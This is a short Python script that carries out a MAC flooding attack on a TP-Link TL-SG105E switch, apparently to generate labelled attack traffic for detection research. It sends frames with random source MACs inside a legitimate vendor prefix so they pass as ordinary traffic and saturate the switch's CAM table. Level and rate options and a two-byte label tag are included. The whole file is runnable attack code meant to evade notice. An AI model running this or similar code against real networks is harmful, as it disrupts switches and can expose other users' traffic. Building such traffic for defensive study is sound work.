#!/usr/bin/env python3
"""MAC flooding (M_F), masquerading.
Floods ordinary IPv4/UDP frames whose random source MACs lie in a legitimate OUI (00:04:9f)
to saturate the CAM table of the TL-SG105E. No distinctive marker or new protocol appears;
the label is only the 2-byte trailing tag (M_F).

Usage: sudo python3 attacks/mac_flooding.py --level 3 --seconds 20
"""
import _boot, argparse, random
import config as C, common as m

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--level", type=int, default=3, choices=[1, 2, 3, 4])
    ap.add_argument("--seconds", type=float, default=20)
    ap.add_argument("--iface", default=C.IFACE)
    a = ap.parse_args()
    rate = C.LEVELS["M_F"][a.level]["new_mac_per_s"]
    tx = m.Sender(a.iface)
    def shot():
        mac = "00:04:9f:%02x:%02x:%02x" % (random.randint(0, 255), random.randint(0, 255), random.randint(0, 255))
        tx.send(m.junk_ipv4_frame(mac, tag=C.TAG["M_F"]))
    n = m.pace(rate, a.seconds, shot); tx.close()
    print(f"[M_F] level{a.level} {rate} new-MAC/s -> {n} frames in {a.seconds}s")

if __name__ == "__main__":
    main()
